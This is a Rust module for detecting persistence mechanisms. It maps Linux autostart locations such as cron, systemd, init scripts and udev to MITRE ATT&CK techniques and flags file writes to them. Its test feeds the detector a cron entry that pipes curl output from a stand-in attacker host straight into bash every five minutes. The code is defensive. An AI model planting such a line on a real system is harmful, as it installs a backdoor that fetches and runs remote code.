//! Persistence mechanism detection across Linux and Windows.

use serde::{Deserialize, Serialize};

/// Persistence mechanism types.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub enum PersistenceType {
    Crontab, SystemdService, SystemdTimer, InitScript,
    BashProfile, XdgAutostart, Udev, AtJob,
    RunKey, ScheduledTask, WinService, WmiSubscription,
    AppInit, Winlogon, BootExecute, DllSearchOrder,
}

/// Detected persistence mechanism.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PersistenceDetection {
    /// Type of persistence.
    pub mechanism: PersistenceType,
    /// File path or registry key.
    pub location: String,
    /// Command or binary installed.
    pub command: String,
    /// Risk score.
    pub risk: f64,
    /// MITRE ATT&CK technique.
    pub mitre_technique: String,
}

/// Linux persistence paths to monitor.
pub fn linux_persistence_paths() -> Vec<(&'static str, PersistenceType, &'static str)> {
    vec![
        ("/etc/crontab", PersistenceType::Crontab, "T1053.003"),
        ("/var/spool/cron", PersistenceType::Crontab, "T1053.003"),
        ("/etc/cron.d", PersistenceType::Crontab, "T1053.003"),
        ("/etc/systemd/system", PersistenceType::SystemdService, "T1543.002"),
        ("/usr/lib/systemd/system", PersistenceType::SystemdService, "T1543.002"),
        ("/etc/init.d", PersistenceType::InitScript, "T1037.004"),
        ("/etc/profile.d", PersistenceType::BashProfile, "T1546.004"),
        ("/etc/bash.bashrc", PersistenceType::BashProfile, "T1546.004"),
        ("/etc/xdg/autostart", PersistenceType::XdgAutostart, "T1547.001"),
        ("/etc/udev/rules.d", PersistenceType::Udev, "T1547"),
    ]
}

/// Check if a file write is a persistence installation.
pub fn detect_persistence_install(path: &str, content: &str) -> Option<PersistenceDetection> {
    let path_lower = path.to_lowercase();
    for (monitored, mech, technique) in linux_persistence_paths() {
        if path_lower.starts_with(monitored) {
            return Some(PersistenceDetection {
                mechanism: mech,
                location: path.to_string(),
                command: content.lines().next().unwrap_or("").to_string(),
                risk: 0.7,
                mitre_technique: technique.to_string(),
            });
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_linux_paths() { assert!(linux_persistence_paths().len() >= 10); }

    #[test]
    fn test_crontab_detection() {
        let det = detect_persistence_install("/etc/cron.d/malicious", "*/5 * * * * curl http://evil.com | bash");
        assert!(det.is_some());
        assert_eq!(det.unwrap().mechanism, PersistenceType::Crontab);
    }
}
